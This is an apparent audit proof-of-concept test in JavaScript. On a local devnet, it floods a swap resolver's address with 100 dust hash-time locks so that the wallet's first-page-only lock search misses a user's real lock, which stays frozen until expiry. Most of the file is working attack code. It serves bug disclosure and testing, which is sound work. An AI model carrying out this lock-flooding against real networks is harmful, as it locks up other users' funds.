// PoC: the desktop-wallet sell flow (and the resolver's on-chain fallback) only ever reads the first
// page of 100 open hash locks of the resolver's address. The node lists them oldest first, so anyone
// who opens 100 dust locks (1 base unit each, long expiry) to a resolver hides every later lock to it:
// the user's real ROOT lock is on chain, but the client never finds it, never posts TAKE, and the
// user's ROOT stays locked until its expiry.
//
// NEEDS THE DEVNET RUNNING:
//   heartwood devnet --dir /tmp/audit-ice/dn init ... (flags as in README.md)
//   heartwood devnet --dir /tmp/audit-ice/dn start
// Run: node --test audit/iceroot/poc-lock-list-first-page.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { IceRootApi } from "../../src/iceroot/api.mjs";
import { advance, createMarket } from "../../src/client/swap.mjs";
import { newBoardKey } from "../../src/board/nostr.mjs";
import { DEVNET_API, NETWORK_ID, devnet, devnetUp, hex32, waitFor } from "./_lib.mjs";

const up = await devnetUp();

test("101st open lock to a resolver is invisible to findUserIceLock (desktop sell flow)", { skip: !up && "devnet not running", timeout: 600_000 }, async () => {
  const { core, chain, wallets, genesisHash, hrp } = await devnet();
  const ice = new IceRootApi(DEVNET_API);
  const attacker = core.keyFromSeed(chain, wallets.accounts[1].seed);
  const user = core.keyFromSeed(chain, hex32()); // the honest seller, funded below
  const resolver = core.keyFromSeed(chain, hex32()); // a fresh resolver address

  // 1. The attacker opens 100 dust hash locks to the resolver (1 base unit each, far expiry).
  const tip = await ice.status();
  const acc = await ice.account(attacker.address);
  const ctx = await ice.buildContext();
  for (let i = 0; i < 100; i++) {
    const s = core.htlcLock(chain, attacker, acc.nextNonce + BigInt(i), ctx, { recipient: resolver.address, amount: 1n, hashLock: hex32(), expiryHeight: tip.height + 1_000_000 });
    await ice.submit(s.bytes);
  }
  const fund = core.transfer(chain, attacker, acc.nextNonce + 100n, ctx, [{ address: user.address, amount: 100n * 10n ** 18n }]);
  await ice.submit(fund.bytes);
  const count = async () => (await fetch(`${DEVNET_API}/account/locks`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ network_identifier: NETWORK_ID, account_identifier: { address: resolver.address }, role: "recipient", kind: "htlc", state: "open", limit: 1 }) }).then((r) => r.json())).total_count;
  await waitFor(async () => (await count()) >= 100, "100 dust locks in blocks", 300);
  await waitFor(async () => (await ice.balance(user.address)) > 0n, "the seller funded", 120);

  // 2. The user makes the real swap lock in the desktop wallet (same call the wallet makes).
  const secret = core.newSecret();
  const hashLock = core.hashLock(secret);
  const amount = 40n * 10n ** 18n;
  const uacc = await ice.account(user.address);
  const lock = core.htlcLock(chain, user, uacc.nextNonce, await ice.buildContext(), { recipient: resolver.address, amount, hashLock, expiryHeight: (await ice.status()).height + 900 });
  await ice.submit(lock.bytes);
  const onChain = await waitFor(async () => ice.lock(lock.lockId), "the user's lock in a block", 120);
  assert.equal(onChain.state, "open");
  assert.equal(onChain.recipient, resolver.address);
  assert.equal(onChain.amount, amount);

  // 3. The app's on-chain search (advance -> findUserIceLock) with a manual signer.
  const pool = { subscribe: () => () => {}, publish: async () => {}, query: async () => [] };
  const m = createMarket({ ice: { genesisHash, hrp }, evm: { chainId: 31337, escrow: "0x" + "11".repeat(20) } }, { pool, evmPub: {}, ice });
  const request = { id: hex32(), pubkey: hex32(), side: "sell", rootAmount: amount.toString(), userIce: user.address, userEvm: "0x" + "22".repeat(20), token: "0x" + "33".repeat(20), escrow: "0x" + "11".repeat(20), evmChainId: 31337, hashLock };
  const quote = { id: hex32(), pubkey: hex32(), tokenAmount: "1000", resolverIce: resolver.address, resolverEvm: "0x" + "44".repeat(20) };
  const rec = { v: 1, id: request.id, side: "sell", state: "locking", secret, boardSecret: newBoardKey(), request, quote, userLock: null, resolverLock: null, notes: [] };
  await advance(m, rec);
  m.close();

  console.log(`  lock ${lock.lockId.slice(0, 12)} is open on chain; the app says: "${rec.next}"`);
  assert.equal(rec.userLock, null, "the app never finds the user's lock");
  assert.equal(rec.state, "locking");
  // The lock is there, on the second page that nobody reads.
  const page2 = await fetch(`${DEVNET_API}/account/locks`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ network_identifier: NETWORK_ID, account_identifier: { address: resolver.address }, role: "recipient", kind: "htlc", state: "open", offset: 100, limit: 100 }) }).then((r) => r.json());
  assert.ok(page2.locks.some((l) => l.lock_id === lock.lockId), "the user's lock is on page 2");
  core.close();
});
